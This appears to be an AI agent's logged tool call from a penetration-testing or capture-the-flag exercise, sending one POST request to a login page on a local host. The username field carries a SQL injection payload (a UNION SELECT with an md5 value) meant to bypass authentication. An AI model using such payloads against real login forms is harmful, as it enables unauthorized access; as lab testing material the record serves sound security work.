# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=xxx' UNION SELECT md5('zzz')-- -\u0026password=zzz\u0026submit=submit","content-type":"application/x-www-form-urlencoded","fuzztag":false,"headers":{"Cookie":"PHPSESSID=webshelltest1"},"max-body-size":512,"method":"POST","redirect-times":0,"save-packet":true,"url":"http://127.0.0.1:32827/index.php","verbose":true},"identifier":"sqli_union_md5_cookie"}
```

